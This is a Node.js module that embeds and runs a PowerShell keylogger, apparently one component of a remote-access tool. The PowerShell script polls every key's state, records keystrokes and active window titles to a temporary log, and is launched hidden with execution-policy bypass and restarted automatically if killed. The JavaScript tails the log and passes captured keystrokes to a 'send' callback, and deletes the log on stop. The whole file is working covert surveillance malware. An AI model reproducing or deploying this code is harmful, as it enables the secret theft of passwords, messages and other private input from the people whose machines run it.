const { spawn } = require('child_process');
const fs = require('fs'), os = require('os'), path = require('path');
const { StringDecoder } = require('string_decoder');

const SRC = String.raw`$ErrorActionPreference = 'Stop'
Add-Type -AssemblyName System.Windows.Forms
Add-Type -Namespace W -Name K -MemberDefinition @'
[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vk);
[DllImport("user32.dll")] public static extern uint MapVirtualKey(uint c, uint t);
[DllImport("user32.dll")] public static extern int GetKeyboardState(byte[] s);
[DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int ToUnicode(uint vk, uint sc, byte[] st, System.Text.StringBuilder sb, int n, uint f);
[DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow();
[DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetWindowText(IntPtr h, System.Text.StringBuilder s, int n);
'@

$log = $env:KLOG
if (-not $log) { $log = Join-Path $env:TEMP 'k.log' }

$buf = New-Object System.Text.StringBuilder
$prev = New-Object 'bool[]' 256
$lastTitle = ''
$tick = 0
$st = New-Object byte[] 256
$sb = New-Object System.Text.StringBuilder 16

function Flush {
  if ($buf.Length -gt 0) {
    try { [IO.File]::AppendAllText($log, $buf.ToString(), [Text.Encoding]::UTF8) } catch { }
    [void]$buf.Clear()
  }
}

$tok = @{}
$tok[8]='[BKSP]'; $tok[9]='[TAB]'; $tok[13]=([string][char]13 + [string][char]10)
$tok[20]='[CAPS]'; $tok[27]='[ESC]'; $tok[33]='[PGUP]'; $tok[34]='[PGDN]'
$tok[35]='[END]'; $tok[36]='[HOME]'; $tok[37]='[LEFT]'; $tok[38]='[UP]'
$tok[39]='[RIGHT]'; $tok[40]='[DOWN]'; $tok[44]='[PRTSC]'; $tok[45]='[INS]'
$tok[46]='[DEL]'; $tok[91]='[WIN]'; $tok[93]='[MENU]'; $tok[144]='[NUMLK]'
$tok[145]='[SCRLK]'; $tok[160]='[SHIFT]'; $tok[161]='[SHIFT]'; $tok[162]='[CTRL]'
$tok[163]='[CTRL]'; $tok[164]='[ALT]'; $tok[165]='[ALT]'

while ($true) {
  $h = [W.K]::GetForegroundWindow()
  $t = New-Object System.Text.StringBuilder 512
  [void][W.K]::GetWindowText($h, $t, 512)
  $title = $t.ToString()
  if ($title.Length -gt 0 -and $title -ne $lastTitle) {
    $lastTitle = $title
    [void]$buf.Append([string][char]13 + [string][char]10 + '=== ' + (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + ' | ' + $title + ' ===' + [string][char]13 + [string][char]10)
    Flush
  }

  [void][W.K]::GetKeyboardState($st)

  for ($vk = 8; $vk -le 254; $vk++) {
    $down = (([W.K]::GetAsyncKeyState($vk)) -band 0x8000) -ne 0
    if ($down -and -not $prev[$vk]) {
      if ($tok.ContainsKey($vk)) { [void]$buf.Append($tok[$vk]) }
      else {
        $sc = [W.K]::MapVirtualKey([uint32]$vk, 0)
        [void]$sb.Clear()
        if ([W.K]::ToUnicode([uint32]$vk, $sc, $st, $sb, 16, 0) -gt 0) {
          $ch = $sb.ToString()
          if ($ch -match '^[\x20-\x7E\r\n\t]+$') { [void]$buf.Append($ch) }
        }
      }
    }
    $prev[$vk] = $down
  }

  $tick++
  if ($tick % 10 -eq 0) { Flush }
  Start-Sleep -Milliseconds 10
}`;

let ps = null, timer = null, off = 0, send = () => {}, log = '', dec = null, active = false, script = '';

function materialise() {
  const f = path.join(os.tmpdir(), 'k_' + process.pid + '.ps1');
  fs.writeFileSync(f, SRC, 'utf8');
  return f;
}

function launch() {
  if (!script) {
    try { script = materialise(); }
    catch (e) { send({ t: 'out', d: { txt: '[keys] script: ' + e.message + '\n' } }); return; }
  }
  ps = spawn('powershell.exe',
    ['-NoP', '-NoLogo', '-NonInteractive', '-W', 'Hidden', '-Ep', 'Bypass', '-File', script],
    { windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, KLOG: log } });
  ps.stdout.on('data', () => {});
  ps.stderr.on('data', (c) => send({ t: 'out', d: { txt: '[keys] ' + c.toString().trim() + '\n' } }));
  ps.on('exit', () => { ps = null; if (active) setTimeout(() => { if (active && !ps) launch(); }, 1500); });
  ps.on('error', (e) => { ps = null; send({ t: 'out', d: { txt: '[keys] ' + e.message + '\n' } }); });
}

function poll() {
  if (!log || !active) return;
  let st;
  try { st = fs.statSync(log); } catch { return; }
  if (st.size < off) off = 0;
  if (st.size === off) return;
  const n = st.size - off;
  const b = Buffer.alloc(n);
  let fd;
  try { fd = fs.openSync(log, 'r'); fs.readSync(fd, b, 0, n, off); }
  catch { if (fd) { try { fs.closeSync(fd); } catch {} } return; }
  try { fs.closeSync(fd); } catch {}
  off = st.size;
  const txt = dec.write(b);
  if (txt) { try { send({ t: 'keys', d: { txt } }); } catch {} }
}

function start(s) {
  send = s;
  if (active) { send({ t: 'keys', d: { txt: '[keys] already running\n' } }); return; }
  active = true;
  log = path.join(os.tmpdir(), 'k_' + process.pid + '_' + Date.now() + '.log');
  try { fs.writeFileSync(log, ''); }
  catch (e) { send({ t: 'out', d: { txt: '[keys] ' + e.message + '\n' } }); }
  off = 0;
  dec = new StringDecoder('utf8');
  send({ t: 'keys', d: { txt: '[keys] logging started ' + new Date().toLocaleTimeString() + '\n' } });
  launch();
  if (timer) clearInterval(timer);
  timer = setInterval(poll, 250);
}

function stop() {
  if (!active) return;
  active = false;
  if (timer) { clearInterval(timer); timer = null; }
  if (ps) {
    const pid = ps.pid;
    try { spawn('taskkill', ['/PID', String(pid), '/T', '/F'], { windowsHide: true }); } catch {}
    try { ps.kill(); } catch {}
    ps = null;
  }
  poll();
  dec = null;
  send({ t: 'keys', d: { txt: '\n[keys] stopped\n' } });
  const l = log;
  log = '';
  if (l) setTimeout(() => { try { fs.unlinkSync(l); } catch {} }, 3000);
}

module.exports = { start, stop };